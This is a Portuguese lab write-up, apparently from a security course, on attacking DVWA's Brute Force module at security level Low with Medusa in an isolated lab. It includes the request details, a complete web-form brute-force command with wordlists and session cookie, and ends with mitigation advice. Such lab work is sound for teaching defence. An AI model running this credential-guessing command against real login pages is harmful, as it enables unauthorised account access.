# 04 — Avaliação da Aplicação Web (DVWA)

Este documento detalha a análise da superfície de autenticação web, a configuração do módulo **Brute Force** da **DVWA (Damn Vulnerable Web Application)** e a execução controlada da auditoria automatizada de formulário HTTP.

---

## 1. Análise do Vetor e Vulnerabilidades

Diferente de serviços de rede como FTP ou SMB, a autenticação em aplicações web ocorre sobre o protocolo **HTTP/HTTPS**, exigindo que a ferramenta de auditoria compreenda parâmetros de formulário, cabeçalhos, *cookies* de sessão e indicadores de sucesso ou falha no corpo da resposta HTML.

No módulo **Brute Force** da DVWA configurado em nível **`Low`**, identificam-se as seguintes fragilidades arquiteturais:

1. **Ausência de Rate Limiting:** O servidor web aceita centenas de requisições consecutivas na mesma rota (`/dvwa/vulnerabilities/brute/`) sem bloquear ou atrasar respostas.
2. **Falta de Mecanismos Anti-Automação:** Não há validação via **CAPTCHA** após falhas seguidas de autenticação.
3. **Ausência de Tokens Anti-CSRF Dinâmicos:** No nível *Low*, a requisição de login não exige um token único validado por sessão a cada envio, facilitando o replay automatizado.
4. **Feedback Explícito de Erro:** A aplicação retorna a mensagem literal `"Username and/or password incorrect."`, permitindo que a ferramenta de auditoria distinga instantaneamente tentativas falhas de logins bem-sucedidos.

---

## 2. Inspeção da Requisição HTTP

Antes de parametrizar o **Medusa**, realizou-se a inspeção da requisição de login (via *DevTools* do navegador ou proxy interceptador) após autenticar inicialmente na DVWA (`admin` / `password`) e definir o nível de segurança como `Low`:

* **Endpoint (URI):** `/dvwa/vulnerabilities/brute/`
* **Método HTTP:** `GET`
* **Parâmetros da Query String:** `username=<USER>&password=<PASS>&Login=Login`
* **Cookies de Sessão Obrigatórios:** `PHPSESSID=<valor_da_sessao>; security=low`
* **Indicador de Falha (String de Negação):** `Username and/or password incorrect.`

---

## 3. Metodologia e Execução no Ambiente Isolado

Utilizou-se o módulo `web-form` do **Medusa** para automatizar o envio das combinações presentes nas *wordlists* customizadas do projeto.

### Parâmetros Específicos do Módulo `web-form` (`-m`)

| Opção do Módulo | Valor Configurado | Função Técnica |
| :--- | :--- | :--- |
| `FORM:` | `dvwa/vulnerabilities/brute/` | Define o caminho relativo do formulário de login no servidor alvo. |
| `FORM-DATA:` | `get?username=&password=&Login=Login` | Especifica o método HTTP (`GET`) e os campos que receberão usuário e senha. |
| `DENY-SIGNAL:` | `Username and/or password incorrect.` | Define o texto que indica falha; qualquer resposta sem essa string é marcada como sucesso. |
| `H:` (Header) | `Cookie: PHPSESSID=...; security=low` | Injeta os *cookies* ativos para manter a sessão autenticada na aplicação DVWA. |

### Registro do Comando Executado

```bash
# Exemplo de estrutura utilizada conforme demonstrado nas aulas (substitua pelo seu PHPSESSID):
medusa -h 192.168.56.102 \
  -U ../wordlists/lab-users.txt \
  -P ../wordlists/lab-passwords.txt \
  -M web-form \
  -m "FORM:dvwa/vulnerabilities/brute/" \
  -m "FORM-DATA:get?username=&password=&Login=Login" \
  -m "DENY-SIGNAL:Username and/or password incorrect." \
  -H "Cookie: PHPSESSID=SEU_SESSION_ID_AQUI; security=low" \
  -t 4 -f
```

(Nota: O valor de PHPSESSID é dinâmico e deve corresponder ao cookie gerado na sua sessão ativa do seu navegador).

4. Validação de Acesso e Evidência
Com a credencial identificada pelo Medusa, realizou-se o teste manual diretamente no formulário web da DVWA (http://192.168.56.102/dvwa/vulnerabilities/brute/), confirmando a exibição da mensagem "Welcome to the password protected area".
Evidência Capturada
5. Impacto e Recomendações Imediatas
Impacto: O comprometimento de contas web permite acesso não autorizado a áreas administrativas, dados sensíveis e funcionalidades críticas da aplicação.
Mitigação Principal: Implementar Rate Limiting por IP/conta, exigir MFA (Autenticação Multifator), aplicar CAPTCHA adaptativo após 3 tentativas falhas e incluir tokens anti-CSRF únicos a cada requisição de formulário.
➡️ Próximo passo: 05 — Avaliação do Protocolo SMB e Password Spraying